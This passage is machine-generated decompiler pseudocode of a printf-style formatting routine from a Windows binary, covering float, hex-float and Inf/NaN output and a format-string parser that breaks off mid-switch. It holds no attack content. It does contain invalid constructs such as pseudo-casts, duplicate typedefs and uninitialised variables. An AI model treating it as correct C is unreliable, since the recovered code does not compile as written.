        if (v5 <= *(int *)((char *)&a3->field_f + 1))
            goto LABEL_140003807;
LABEL_1400036bc:
        v6 = v5 - v4;
        *(int *)&a3->field_c = v6;
        if (v4 > 0 || !(v7 = a3->field_8, !(*(char *)((void*)&v7 + 1) & 8)))
            goto LABEL_1400036c9;
        if (i <= 0 || !(*(char *)((void*)&v7 + 1) & 16))
            goto LABEL_1400036e4;
LABEL_1400039d7:
        if (!*(short *)&a3->padding_1a[6])
            goto LABEL_1400036e0;
LABEL_140003961:
        l = v6;
        v9 = (i + 2) / 3;
        if (v9 == 1)
            goto LABEL_1400036e0;
        while (l > 0)
        {
            l -= 1;
            *(int *)&a3->field_c = l;
            if (!(v9 - 1 - v6 + l))
            {
                v6 = l;
                goto LABEL_1400036e0;
            }
        }
LABEL_140003723:
        if (!a0)
            goto LABEL_14000372c;
        goto LABEL_140003820;
    }
    else
    {
        if (v1 || *(int *)((char *)&a3->field_f + 1) >= 0)
        {
LABEL_140003807:
            *(int *)&a3->field_c = -0x1;
            if (!a0)
            {
LABEL_14000372c:
                v10 = a3->field_8;
LABEL_14000372f:
                if (*(char *)((void*)&v10 + 1) & 1)
                {
                    sub_140002820(43, a3);
                    goto LABEL_140003750;
                }
                else if (v10 & 64)
                {
                    sub_140002820(32, a3);
                    goto LABEL_140003750;
                }
            }
            goto LABEL_140003820;
        }
        v6 = -*(int *)((char *)&a3->field_f + 1);
        *(int *)&a3->field_c = v6;
        if (*((char *)&a3->field_8 + 1) & 8)
        {
LABEL_1400036c9:
            v6 -= 1;
            *(int *)&a3->field_c = v6;
            if (i > 0 && *((char *)&a3->field_8 + 1) & 16)
                goto LABEL_1400039d7;
            goto LABEL_1400036e0;
        }
LABEL_1400036e4:
        if (!a0)
        {
            v10 = a3->field_8;
            if (v10 & 448)
            {
                v11 = v6 - 1;
                *(int *)&a3->field_c = v11;
                if (!v11 || *(char *)((void*)&v10 + 1) & 6)
                    goto LABEL_14000372f;
                goto LABEL_1400038e3;
            }
            if (*(char *)((void*)&v10 + 1) & 6)
                goto LABEL_140003750;
            v12 = v6 - 1;
LABEL_1400038e6:
            *(int *)&a3->field_c = v12;
            do
            {
                sub_140002820(32, a3);
                j = *(int *)&a3->field_c;
                *(unsigned int *)&a3->field_c = j - 1;
            } while (j > 0);
            goto LABEL_140003723;
        }
        else
        {
            v13 = v6 - 1;
            *(int *)&a3->field_c = v13;
            if (v13 && !(a3->field_8 & 0x600))
            {
LABEL_1400038e3:
                v12 = v6 - 2;
                goto LABEL_1400038e6;
            }
LABEL_140003820:
            sub_140002820(45, a3);
        }
    }
LABEL_140003750:
    if (*(int *)&a3->field_c > 0 && (a3->field_8 & 0x600) == 0x200)
    {
        *(unsigned int *)&a3->field_c = *(int *)&a3->field_c - 1;
        do
        {
            sub_140002820(48, a3);
            k = *(int *)&a3->field_c;
            *(unsigned int *)&a3->field_c = k - 1;
        } while (k > 0);
    }
    if (i > 0)
    {
        while (1)
        {
            v16 = 48;
            if (*v2)
            {
                v16 = *v2;
                v2 += 1;
            }
            sub_140002820(v16, a3);
            v18 = i - 1;
            if (i == 1)
                break;
            i = v18;
            if (*((char *)&a3->field_8 + 1) & 16 && !(i = v18, !*(short *)&a3->padding_1a[6] || (i = v18, (unsigned int)(i * 2863311531) > 0x55555555)))
            {
                sub_140002880(&a3->padding_1a[6], 1, a3);
                i = v18;
            }
        }
        if (*(int *)((char *)&a3->field_f + 1) <= 0)
        {
            i = v18;
            if (!(*((char *)&a3->field_8 + 1) & 8))
            {
                *(unsigned int *)((char *)&a3->field_f + 1) = *(int *)((char *)&a3->field_f + 1) - 1;
                return;
            }
LABEL_140003898:
            sub_140003530(a3);
            if (i)
            {
                v19 = *(int *)((char *)&a3->field_f + 1);
LABEL_1400038a7:
                *(int *)((char *)&a3->field_f + 1) = v19 + i;
                do
                {
                    v20 = i;
                    sub_140002820(48, a3);
                    i = v20 + 1;
                } while (i);
            }
        }
        else
        {
            sub_140003530(a3);
        }
        while (1)
        {
            v21 = *(int *)((char *)&a3->field_f + 1);
            *(unsigned int *)((char *)&a3->field_f + 1) = v21 - 1;
            if (v21 <= 0)
                break;
            v22 = 48;
            if (*v2)
            {
                v22 = *v2;
                v2 += 1;
            }
            sub_140002820(v22, a3);
        }
        return;
    }
    sub_140002820(48, a3);
    v19 = *(int *)((char *)&a3->field_f + 1);
    if (v19 > 0 || *((char *)&a3->field_8 + 1) & 8)
        goto LABEL_140003898;
    if (!i)
    {
        *(unsigned int *)((char *)&a3->field_f + 1) = v19 - 1;
        return;
    }
    goto LABEL_1400038a7;
}


typedef struct ustruct_4 {
    void* field_0;
    char field_8[4];
    unsigned int field_c;
    int field_10;
    int field_14;
    unsigned short field_18;
    char padding_1a[6];
    unsigned short field_20;
    char padding_22[1];
    unsigned short field_23;
    char padding_25[2];
    unsigned int field_27;
    unsigned int field_2b;
} ustruct_4;

void sub_140003a60(unsigned int a0, char *a1, int a2, ustruct_4 *a3)
{
    int v1;  // r10d
    int v2;  // r8d
    unsigned int v11;  // ecx
    unsigned long v3;  // rsi
    int v4;  // r8d
    int v5;  // ecx
    int v6;  // ecx
    int v7;  // ecx
    int i;  // eax
    int v9;  // eax
    int v10;  // ecx

    v1 = 1;
    v2 = a2 - 1;
    v3 = v2;
    v4 = v2 >> 31;
    v5 = (long long)(v3 * 1717986919) >> 0x22;
    v6 = v5 - v4;
    if (v5 != v4)
    {
        do
        {
            v7 = v6 >> 31;
            v1 += 1;
            i = (long long)(v6 * 1717986919) >> 0x22;
            v6 = i - v7;
        } while (i != v7);
    }
    v9 = *(int *)((char *)&a3->field_2b + 1);
    if (v9 == -0x1)
    {
        *(int *)((char *)&a3->field_2b + 1) = 2;
        v9 = 2;
    }
    if (v9 <= v1)
        v9 = v1;
    v10 = v9 + 2;
    a3->field_c = ((int)a3->field_c <= v10 ? 0xffffffff : a3->field_c - v10);
    sub_140003680(a0, a1, 1, a3);
    v11 = (unsigned int)a3->field_8;
    a3->field_10 = *(int *)((char *)&a3->field_2b + 1);
    *(unsigned int *)a3->field_8 = v11 | 448;
    sub_140002820((char)v11 & 32 | 69, a3);
    a3->field_c = a3->field_c + v9 + 1;
    sub_140003180(v3, a3);
    return;
}


typedef struct ustruct_5 {
    void* field_0;
    unsigned int field_8;
    int field_c;
    int field_10;
    int field_14;
    unsigned short field_18;
    char padding_1a[6];
    unsigned short field_20;
    char padding_22[1];
    unsigned short field_23;
    char padding_25[2];
    unsigned int field_27;
    unsigned int field_2b;
} ustruct_5;

typedef struct st_140002730_0 {
    unsigned long long field_0;
    unsigned int field_8;
} st_140002730_0;

void sub_140003b40(long double *a0, ustruct_5 *a1)
{
    long double v4;  // mm7
    unsigned int v5;  // r8d
    unsigned long v6;  // rsi
    st_140002730_0 v0;  // [bp-0x38]
    unsigned int v1;  // [bp-0x20]
    int v2;  // [bp-0x1c]

    v4 = *a0;
    if (a1->field_10 >= 0)
    {
        v5 = a1->field_10 + 1;
    }
    else
    {
        a1->field_10 = 6;
        v5 = 7;
    }
    *(long double *)&v0.field_0 = v4;
    v6 = sub_140002730(2, &v0, v5, &v2, &v1);
    if (v2 != -0x8000)
    {
        sub_140003a60(v1, v6, v2, a1);
        sub_140004db0(v6);
    }
    else
    {
        sub_140002bc0(v1, v6, a1);
        sub_140004db0(v6);
    }
    return;
}


typedef struct ustruct_6 {
    void* field_0;
    char field_8[4];
    unsigned int field_c;
    int field_10;
    int field_14;
    unsigned short field_18;
    char padding_1a[9];
    unsigned short field_23;
    char padding_25[2];
    unsigned int field_27;
    unsigned int field_2b;
} ustruct_6;

typedef struct st_140002730_0 {
    unsigned long long field_0;
    unsigned int field_8;
} st_140002730_0;

void sub_140003be0(long double *a0, ustruct_6 *a1)
{
    int v4;  // r8d
    long double v5;  // mm7
    unsigned long v6;  // rax
    int v7;  // eax
    int v8;  // eax
    unsigned short v9;  // cx
    int v10;  // edx
    st_140002730_0 v0;  // [bp-0x38]
    unsigned int v1;  // [bp-0x20]
    int v2;  // [bp-0x1c]

    v4 = a1->field_10;
    v5 = *a0;
    if (v4 < 0)
    {
        a1->field_10 = 6;
        v4 = 6;
    }
    *(long double *)&v0.field_0 = v5;
    v6 = sub_140002730(3, &v0, v4, &v2, &v1);
    if (v2 != -0x8000)
    {
        sub_140003680(v1, v6, v2, a1);
        v7 = a1->field_c;
        while (1)
        {
            v8 = v7 - 1;
            a1->field_c = v8;
            if (v7 <= 0)
                break;
            v9 = (unsigned short)a1->field_8;
            if (*(char *)((void*)&v9 + 1) & 64 || (v10 = *(int *)((char *)&a1->field_23 + 1), *(int *)((char *)&a1->field_27 + 1) > v10))
            {
                if (!(*(char *)((void*)&v9 + 1) & 32))
                {
                    *((char *)a1->field_0 + *(int *)((char *)&a1->field_23 + 1)) = 32;
                    v10 = *(int *)((char *)&a1->field_23 + 1);
                    v8 = a1->field_c;
                }
                else
                {
                    fputc(32, a1->field_0);
                    v10 = *(int *)((char *)&a1->field_23 + 1);
                    v8 = a1->field_c;
                }
            }
            *(unsigned int *)((char *)&a1->field_23 + 1) = v10 + 1;
            v7 = v8;
        }
    }
    else
    {
        sub_140002bc0(v1, v6, a1);
    }
    sub_140004db0(v6);
    return;
}


typedef struct ustruct_5 {
    void* field_0;
    unsigned int field_8;
    int field_c;
    int field_10;
    int field_14;
    unsigned short field_18;
    char padding_1a[6];
    unsigned short field_20;
    char padding_22[1];
    unsigned short field_23;
    char padding_25[2];
    unsigned int field_27;
    unsigned int field_2b;
} ustruct_5;

typedef struct st_140002730_0 {
    unsigned long long field_0;
    unsigned int field_8;
} st_140002730_0;

void sub_140003cc0(long double *a0, ustruct_5 *a1)
{
    int v4;  // r8d
    long double v5;  // mm7
    unsigned long v6;  // rsi
    unsigned int v7;  // eax
    unsigned int v8;  // eax
    int v9;  // eax
    unsigned int v10;  // eax
    st_140002730_0 v0;  // [bp-0x48]
    unsigned int v1;  // [bp-0x30]
    int v2;  // [bp-0x2c]

    v4 = a1->field_10;
    v5 = *a0;
    if (v4 < 0)
    {
        a1->field_10 = 6;
        v4 = 6;
    }
    else if (!v4)
    {
        a1->field_10 = 1;
        v4 = 1;
    }
    *(long double *)&v0.field_0 = v5;
    v6 = sub_140002730(2, &v0, v4, &v2, &v1);
    if (v2 != -0x8000)
    {
        v7 = a1->field_8 & 0x800;
        if (v2 >= -0x3 && v2 <= a1->field_10)
        {
            if (v7)
            {
                a1->field_10 = a1->field_10 - v2;
            }
            else
            {
                v8 = strlen(v6);
                v9 = v8 - v2;
                a1->field_10 = v9;
                if ((int)(v8 - v2) < 0 && a1->field_c > 0)
                    a1->field_c = v9 + a1->field_c;
            }
            sub_140003680(v1, v6, v2, a1);
            while (1)
            {
                v10 = a1->field_c;
                a1->field_c = v10 - 1;
                if ((int)v10 <= 0)
                    break;
                sub_140002820(32, a1);
            }
        }
        else
        {
            a1->field_10 = (!v7 ? (unsigned int)strlen(v6) - 1 : a1->field_10 - 1);
            sub_140003a60(v1, v6, v2, a1);
        }
    }
    else
    {
        sub_140002bc0(v1, v6, a1);
    }
    sub_140004db0(v6);
    return;
}


typedef struct ustruct_8 {
    void* field_0;
    unsigned int field_8;
    unsigned int field_c;
    unsigned int field_10;
    unsigned int field_14;
    unsigned short field_18;
    char padding_1a[6];
    unsigned short field_20;
    char padding_22[2];
    int field_24;
    int field_28;
} ustruct_8;

void sub_140003e20(unsigned long long a0, short a1, ustruct_8 *a2)
{
    unsigned int v4;  // r10d
    unsigned long long v5;  // r9
    unsigned long iter;  // rsi
    unsigned int v15;  // edx
    unsigned int v16;  // eax
    unsigned long v17;  // rcx
    char v18;  // al
    int v19;  // r9d
    unsigned int v20;  // r13d
    char *v21;  // rax
    unsigned int v22;  // ecx
    int v23;  // eax
    unsigned int v6;  // r12d
    int v24;  // r11d
    int v25;  // r8d
    int v26;  // r8d
    int node;  // r11d
    int v28;  // edx
    int k;  // eax
    int v30;  // r9d
    int l;  // eax
    int i;  // eax
    unsigned int v33;  // ecx
    short v7;  // r8w
    unsigned int v34;  // eax
    char v8;  // cl
    unsigned long long v9;  // rdx
    unsigned int v10;  // edx
    unsigned int v11;  // r10d
    unsigned long long v12;  // r9
    unsigned long long v13;  // rdx
    unsigned short v0[17];  // [bp-0x5a]

    v4 = a2->field_10;
    v5 = a0;
    if (a1 || a0)
    {
        v7 = a1 - 3;
        if (v4 <= 14)
        {
            v12 = v5 >> 1;
            v13 = 4 << ((char)(14 - v4) * 4 & 63);
            v9 = v13 + v12;
            if ((long long)(v13 + v12) < 0)
            {
                v7 = a1 + 1;
                v6 = v7;
                v5 = v9 >> 3 >> ((char)(15 - v4) * 4 & 63);
                goto LABEL_140003f2c;
            }
            else
            {
                v6 = v7;
                goto LABEL_140003f5b;
            }
        }
        v6 = v7;
        v10 = 16;
        if (!v5 && (int)v4 <= 0)
        {
LABEL_140003f79:
            v11 = a2->field_8;
            goto LABEL_140003f81;
        }
    }
    else if (v4 <= 14)
    {
        v6 = 0;
        v7 = 0;
        v8 = (char)(14 - v4) * 4;
        v9 = 4 << (v8 & 63);
LABEL_140003f5b:
        v5 = v9 * 2 >> ((char)(15 - v4) * 4 & 63);
        if (!v5 && !v4)
            goto LABEL_140003f79;
LABEL_140003f2c:
        v10 = v4 + 1;
    }
    else if ((int)v4 > 0)
    {
        v6 = 0;
        v7 = 0;
        v5 = 0;
        v10 = 16;
    }
    else
    {
        v11 = a2->field_8;
        v6 = 0;
        v7 = 0;
LABEL_140003f81:
        v21 = &v0[1];
        if (!(v11 & 0x800))
            goto LABEL_140003f95;
        goto LABEL_140003f8d;
    }
    v11 = a2->field_8;
    iter = &v0[1];
    do
    {
        v15 = v10;
        v16 = (unsigned int)v5 & 15;
        if (v15 != 1)
        {
            if ((int)a2->field_10 > 0)
                a2->field_10 = a2->field_10 - 1;
            v17 = iter;
            goto LABEL_140003ed5;
        }
        else if (&v0[1] < iter || v11 & 0x800 || (int)a2->field_10 > 0)
        {
            *(char *)iter = 46;
            v17 = iter + 1;
LABEL_140003ed5:
            if (!v16)
            {
                if (&v0[1] >= v17 && (int)a2->field_10 < 0)
                {
                    iter = v17;
                    continue;
                }
                goto LABEL_140003ea0;
            }
            goto LABEL_140003ed9;
        }
        else
        {
            if (v16)
            {
                v17 = iter;
            }
            else if (!a2->field_10)
            {
                *(char *)iter = 48;
                iter += 1;
                break;
            }
LABEL_140003ed9:
            if (v16 <= 9)
            {
LABEL_140003ea0:
                v18 = (char)v16 + 48;
                goto LABEL_140003ea3;
            }
            else
            {
                v18 = (char)v16 + 55 | (char)v11 & 32;
LABEL_140003ea3:
                *(char *)v17 = v18;
                iter = v17 + 1;
            }
        }
    } while ((v5 >>= 4, v10 = v15 - 1, v15 != 1));
    if (iter != &v0[1])
    {
        v19 = a2->field_c;
        v20 = 2;
        if (v19 <= 0)
            goto LABEL_140003faf;
        v20 = 2;
LABEL_1400040bc:
        v22 = (unsigned int)(unsigned short [17])(iter - (char *)&v0[1]);
        if ((int)a2->field_10 > 0)
            v22 += a2->field_10;
        v23 = v7 >> 31;
        v24 = v22 + 6 - ((v11 & 448) < 1);
        v25 = (long long)(v7 * 1717986919) >> 0x22;
        v26 = v25 - v23;
        node = v24;
        if (v25 != v23)
        {
            do
            {
                node += 1;
                v28 = v26 >> 31;
                k = (long long)(v26 * 1717986919) >> 0x22;
                v26 = k - v28;
            } while (k != v28);
            v20 = (unsigned short)(node - v24) + 2;
            v24 = node;
        }
        if (v19 > v24)
        {
            v30 = v19 - v24;
            if (v11 & 0x600)
                goto LABEL_140004226;
            a2->field_c = v30 - 1;
            do
            {
                sub_140002820(32, a2);
                l = a2->field_c;
                a2->field_c = l - 1;
            } while (l > 0);
            v11 = a2->field_8;
            if (!((char)v11 & 128))
            {
LABEL_140003fb9:
                if (v11 & 0x100)
                {
                    sub_140002820(43, a2);
                }
                else if (v11 & 64)
                {
                    sub_140002820(32, a2);
                }
            }
            else
            {
LABEL_140004180:
                sub_140002820(45, a2);
            }
        }
        else
        {
            v30 = -0x1;
LABEL_140004226:
            a2->field_c = v30;
            goto LABEL_140003faf;
        }
    }
    else
    {
        if ((int)a2->field_10 <= 0)
            goto LABEL_140003f81;
LABEL_140003f8d:
        *(uint8_t *)&v0[1] = 46;
        v21 = (char *)&v0[1] + 1;
LABEL_140003f95:
        v19 = a2->field_c;
        *v21 = 48;
        iter = v21 + 1;
        v20 = 2;
        if (v19 > 0)
            goto LABEL_1400040bc;
LABEL_140003faf:
        if ((char)v11 & 128)
            goto LABEL_140004180;
        goto LABEL_140003fb9;
    }
    sub_140002820(48, a2);
    sub_140002820((char)a2->field_8 & 32 | 88, a2);
    if ((int)a2->field_c > 0 && *((char *)&a2->field_8 + 1) & 2)
    {
        a2->field_c = a2->field_c - 1;
        do
        {
            sub_140002820(48, a2);
            i = a2->field_c;
            a2->field_c = i - 1;
        } while (i > 0);
    }
    if (&v0[1] < iter)
    {
        do
        {
            v33 = *(char *)(iter - 1);
            iter -= 1;
            if (v33 == 46)
            {
                sub_140003530(a2);
            }
            else if (v33 == 44)
            {
                *v0 = a2->field_20;
                if (a2->field_20)
                    sub_140002880(v0, 1, a2);
            }
            else
            {
                sub_140002820(v33, a2);
            }
        } while (iter != &v0[1]);
    }
    while (1)
    {
        v34 = a2->field_10;
        a2->field_10 = v34 - 1;
        if ((int)v34 <= 0)
            break;
        sub_140002820(48, a2);
    }
    sub_140002820((char)a2->field_8 & 32 | 80, a2);
    a2->field_c = a2->field_c + v20;
    a2->field_8 = a2->field_8 | 448;
    sub_140003180(v6, a2);
    return;
}


typedef struct ustruct_7 {
    void* field_0;
    char field_8[4];
    int field_c;
    int field_10;
    int field_14;
    unsigned short field_18;
    char padding_1a[6];
    unsigned short field_20;
    char padding_22[1];
    unsigned short field_23;
    char padding_25[2];
    unsigned int field_27;
    unsigned int field_2b;
} ustruct_7;


int sub_1400042e0(unsigned int a0, char *a1, int a2, char *a3, void* *a4)
{
    void* *v20;  // r14
    unsigned int *err;  // rax
    unsigned int v30;  // r11d
    unsigned int v31;  // ebx
    void* *v32;  // r14
    char *v33;  // r12
    unsigned long long v34;  // rcx
    unsigned int v35;  // eax
    int v36;  // eax
    void* *v37;  // rcx
    int v38;  // edx
    void* v39;  // rax
    unsigned int v22;  // edi
    int v40;  // ecx
    void* v42;  // rcx
    unsigned long long v43;  // rdx
    void* v44;  // rdx
    unsigned int v45;  // eax
    void* *v46;  // rsi
    void* *v47;  // rsi
    void* v48;  // rdx
    void* v49;  // rdx
    int v23;  // ecx
    void* v50;  // rdx
    unsigned long long v51;  // r8
    short v52;  // r9w
    unsigned int v53;  // r11d
    short v54;  // dx
    unsigned int v55;  // r10d
    unsigned short v56;  // dx
    unsigned long long v57;  // rcx
    unsigned int v58;  // r8d
    unsigned int v59;  // ecx
    char v24;  // dl
    unsigned short v62;  // dx
    void* v63;  // rax
    unsigned short v64;  // dx
    unsigned short v65;  // cx
    unsigned short v66;  // cx
    void* v67;  // r14
    int v68;  // eax
    char *v25;  // r15
    unsigned short v26;  // ax
    char v27;  // dl
    int *v28;  // r10
    char *iter;  // rsi
    int *v0;  // [bp-0xd0]
    char *v1;  // [bp-0xc8], Other Possible Types: void*
    unsigned long long v2;  // [bp-0xc0]
    unsigned int v3;  // [bp-0xb8]
    unsigned int v4;  // [bp-0xb4]
    int *v5;  // [bp-0xb0]
    uint80_t v6;  // [bp-0xa8], Other Possible Types: void*
    char v7;  // [bp-0x8a]
    char v8;  // [bp-0x88]
    void* v9;  // [bp-0x88], Other Possible Types: char, unsigned int, unsigned short
    ustruct_7 v10;  // [bp-0x78]
    int v12[3];  // [bp-0x6c]
    unsigned short v14;  // [bp-0x60]
    unsigned int v15;  // [bp-0x5c]
    unsigned short v16;  // [bp-0x58]
    int v17;  // [bp-0x54]
    unsigned int v18;  // [bp-0x4c]

    v20 = a4;
    err = _errno();
    v22 = a0 & 0x6000;
    v14 = 0;
    v12 = (int (32 bits)[3])_INSERT(CONCAT(v12, 0), 4, 0xfffffffdffffffff);
    v16 = 0;
    v23 = *a3;
    v10.field_0 = a1;
    *(uint32_t *)v10.field_8 = v22;
    v24 = v23;
    *v12 = 0xffffffff;
    v15 = 0;
    v17 = 0;
    v18 = 0xffffffff;
    if (!v23)
        return v23;
    v4 = errno;
    v25 = a3 + 1;
    v5 = &v12[0];
    while (1)
    {
        if (v23 != 37)
        {
            v26 = *(uint32_t *)v10.field_8;
            if (*(char *)((void*)&v26 + 1) & 64 || a2 > v17)
            {
                if (!(*(char *)((void*)&v26 + 1) & 32))
                    *((char *)v10.field_0 + v17) = v24;
                else
                    fputc(v23, v10.field_0);
            }
            v17 += 1;
        }
        else
        {
            v27 = *v25;
            *(uint32_t *)v10.field_8 = v22;
            *(unsigned long long *)v12 = 0xffffffffffffffff;
            if (!v27)
                return v17;
            v28 = v5;
            iter = v25;
            v30 = 0;
            v31 = 0;
            while (1)
            {
                v33 = iter + 1;
                v34 = v27;
                switch (v27)
                {
                case 32:
                    if (v31)
                        goto LABEL_140004450;
                    v27 = iter[1];
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 64;
                    iter = v33;
                    break;
                case 35:
                    if (v31)
                        goto LABEL_140004450;
                    v27 = iter[1];
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 0x800;
                    iter = v33;
                    break;
                case 37:
                    v25 = v33;
                    sub_140002820(37, &v10);
                    v20 = v32;
                    goto LABEL_1400043a6;
                case 39:
                    if (v31)
                        goto LABEL_140004450;
                    v0 = v28;
                    v3 = v30;
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 0x1000;
                    v1 = &v8;
                    v9 = 0;
                    v35 = sub_1400078a0(&v7, localeconv()->thousands_sep, 16, v1);
                    v30 = v3;
                    v28 = v0;
                    if ((int)v35 > 0)
                        v16 = v7;
                    v27 = iter[1];
                    v15 = v35;
                    iter = v33;
                    break;
                case 42:
                    if (!v28)
                    {
LABEL_1400047f8:
                        v27 = iter[1];
                        v31 = 4;
                        iter = v33;
                        break;
                    }
                    else if (!(v31 & 0xfffffffd))
                    {
                        v36 = *(int *)v32;
                        v37 = v32 + 1;
                        v12[1] = v36;
                        if (v36 >= 0)
                        {
LABEL_140004a1d:
                            v27 = iter[1];
                            v32 = v37;
                            iter = v33;
                            v28 = 0;
                            break;
                        }
                        else if (!v31)
                        {
                            *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 0x400;
                            *v12 = -*(unsigned int *)v12;
                            goto LABEL_140004a1d;
                        }
                        else
                        {
                            v27 = iter[1];
                            v32 = v37;
                            iter = v33;
                            v28 = 0;
                            v12[1] = 0xffffffff;
                            v31 = 2;
                            break;
                        }
                    }
                    else
                    {
                        v27 = iter[1];
                        v28 = 0;
                        iter = v33;
                        v31 = 4;
                        break;
                    }
                case 43:
                    if (v31)
                        goto LABEL_140004450;
                    v27 = iter[1];
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 0x100;
                    iter = v33;
                    break;
                case 45:
                    if (v31)
                        goto LABEL_140004450;
                    v27 = iter[1];
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 0x400;
                    iter = v33;
                    break;
                case 46:
                    if (v31 > 1)
                        goto LABEL_1400047f8;
                    v27 = iter[1];
                    v12[1] = 0;
                    iter = v33;
                    v28 = &v12[1];
                    v31 = 2;
                    break;
                case 48:
                    switch (v31)
                    {
                    case 0:
                        v27 = iter[1];
                        *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 0x200;
                        iter = v33;
                        break;
                        break;
                    default:
                        if (v31 > 3)
                            goto LABEL_14000461a;
                        v34 = 48;
LABEL_140004aff:
                        if (v31 == 2)
                            v31 = 3;
LABEL_140004432:
                        if (!v28)
                        {
LABEL_140004450:
                            v27 = iter[1];
                            iter = v33;
                            break;
                        }
                        else if (*v28 >= 0)
                        {
                            *v28 = v34 + *v28 * 10 - 48;
                            goto LABEL_140004450;
                        }
                        else
                        {
                            v27 = iter[1];
                            iter = v33;
                            *v28 = (unsigned int)v34 - 48;
                            break;
                        }
                    }
                case 65:
                    v45 = *(uint32_t *)v10.field_8;
                    v44 = *v32;
                    if ((char)v45 & 4)
                    {
LABEL_140004659:
                        v51 = *(long long *)v44;
                        v52 = (int)v44[8];
                        v53 = v52;
                        v54 = v52;
                        v55 = (unsigned int)(v51 >> 32) & 0x7fffffff | (unsigned int)v51;
                        if (0xfffe - ((-v55 | v55) >> 31 | v53 * 2 & 0xffff) & 0xffffffff0000)
                            goto LABEL_140004b0f;
                        if (v54 < 0)
                            *(uint32_t *)v10.field_8 = v45 | 128;
                        if (!(v54 & 0x7fff))
                        {
                            v57 = v51;
                            v56 = (v51 ? 49154 : v54 & 0x7fff);
LABEL_140004a9f:
                            sub_140003e20(v57, v56, &v10);
                            goto LABEL_140004760;
                        }
                        else if ((v54 & 0x7fff) != 0x7fff || v55)
                        {
                            v56 = (v54 & 0x7fff) - 0x3fff;
                            v57 = v51;
                            goto LABEL_140004a9f;
                        }
                        else
                        {
                            sub_140002bc0(v53 & 0x8000, "Inf", &v10);
                            goto LABEL_140004760;
                        }
                    }
                    else
                    {
LABEL_140004832:
                        v58 = v44 >> 32;
                        if ((int)(0x7ff00000 - ((-(unsigned int)v44 | (unsigned int)v44) >> 31 | v58 & 0x7fffffff)) >= 0)
                        {
                            v1 = v44;
                            v59 = v2;
                            if ((short)v59 < 0)
                                *(uint32_t *)v10.field_8 = v45 | 128;
                            if ((v58 & 0x7ff00000) == 0x7ff00000 && !(v58 & 0xfffff) && !(unsigned int)v44 && (v58 & 0xfffff || (unsigned int)v44 || v58 & 0x7ff00000))
                            {
                                sub_140002bc0(v59 & 0x8000, "Inf", &v10);
                                goto LABEL_140004760;
                            }
                            else
                            {
                                v62 = v59;
                                v63 = v1;
                                v64 = v62 & 0x7fff;
                                if (v62 & 0x7fff)
                                {
                                    if ((short)v64 <= 0x3c00)
                                    {
                                        v65 = 15361 - (v62 & 0x7fff);
                                        v63 >>= (char)v65 & 63;
                                        v66 = v65 + v64;
                                    }
                                    else
                                    {
                                        if (!(v62 & 0x7fff))
                                            goto LABEL_140004c64;
                                        v66 = v64;
                                    }
                                    v56 = v66 - 0x3ffc;
                                    goto LABEL_140004a98;
                                }
                                else
                                {
LABEL_140004c64:
                                    v56 = (v63 ? 64517 : v62 & 0x7fff);
LABEL_140004a98:
                                    v57 = v63 >> 3;
                                    goto LABEL_140004a9f;
                                }
                            }
                        }
                        else
                        {
LABEL_140004b0f:
                            sub_140002bc0(0, "NaN", &v10);
                            goto LABEL_140004760;
                        }
                    }
                case 67:
                    v12[1] = 0xffffffff;
                    v46 = v32 + 1;
LABEL_1400048d3:
                    v20 = v46;
                    v25 = v33;
                    v9 = *(int *)v32;
                    sub_140002880(&v9, 1, &v10);
                    goto LABEL_1400043a6;
                case 69:
                    v50 = *v32;
                    if ((char)*(uint32_t *)v10.field_8 & 4)
                    {
LABEL_1400047a8:
                        *(long double *)&v6 = *(long double *)v50;
                        sub_140003b40(&v6, &v10);
                        goto LABEL_140004760;
                    }
                    else
                    {
LABEL_140004905:
                        v1 = v50;
                        v6 = v1;
                        sub_140003b40(&v6, &v10);
                        goto LABEL_140004760;
                    }
                case 70:
                    v49 = *v32;
                    if ((char)*(uint32_t *)v10.field_8 & 4)
                    {
LABEL_140004780:
                        *(long double *)&v6 = *(long double *)v49;
                        sub_140003be0(&v6, &v10);
                        goto LABEL_140004760;
                    }
                    else
                    {
LABEL_14000492f:
                        v1 = v49;
                        v6 = v1;
                        sub_140003be0(&v6, &v10);
                        goto LABEL_140004760;
                    }
                case 71:
                    v48 = *v32;
                    if ((char)*(uint32_t *)v10.field_8 & 4)
                    {
LABEL_140004745:
                        *(long double *)&v6 = *(long double *)v48;
                        sub_140003cc0(&v6, &v10);
                    }
                    else
                    {
LABEL_140004959:
                        v1 = v48;
                        v6 = v1;
                        sub_140003cc0(&v6, &v10);
                    }
LABEL_140004760:
                    v20 = v32 + 1;
                    v25 = v33;
                    goto LABEL_1400043a6;
                case 73:
                    v27 = iter[1];
                    if (v27 != 54)
                    {
                        if (v27 == 0x33)
                        {
                            if (iter[2] != 50)
                                goto LABEL_14000461a;
                            v27 = iter[3];
                            v30 = 2;
                            iter += 3;
                            v31 = 4;
                            break;
                        }
                        else
                        {
                            iter = v33;
                            v30 = 3;
                            v31 = 4;
                            break;
                        }
                    }
                    else
                    {
                        if (iter[2] != 52)
                        {
LABEL_14000461a:
                            sub_140002820(37, &v10);
                            v20 = v32;
                            goto LABEL_1400043a6;
                        }
                        else
                        {
                            v27 = iter[3];
                            v30 = 3;
                            iter += 3;
                            v31 = 4;
                            break;
                        }
                    }
                case 76:
                    v27 = iter[1];
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 | 4;
                    iter = v33;
                    v31 = 4;
                    break;
                case 83:
                    v47 = v32 + 1;
LABEL_140004ab1:
                    v67 = *v32;
                    if (!*v32)
                        v67 = L"(null)";
                    v68 = *(unsigned int *)((void*)v12 + 4);
                    if (v68 >= 0)
                        sub_140002880(v67, sub_1400073e0(v67, v68), &v10);
                    else
                        sub_140002880(v67, wcslen(v67), &v10);
                    v20 = v47;
                    v25 = v33;
                    goto LABEL_1400043a6;
                case 88: case 111: case 117: case 120:
                    *(uint32_t *)v10.field_8 = *(uint32_t *)v10.field_8 & 0xfffffeff;
                    if (v30 == 3)
                    {
                        v39 = *v32;
                    }
                    else if (v30 != 2)
                    {
                        v38 = *(int *)v32;
                        v39 = v38 & 0xffff;
                        if (v30 != 1)
                        {
                            v39 = v38;
                            if (v30 == 5)
                                v39 = v38 & 0xff;
                        }
                    }
                    else
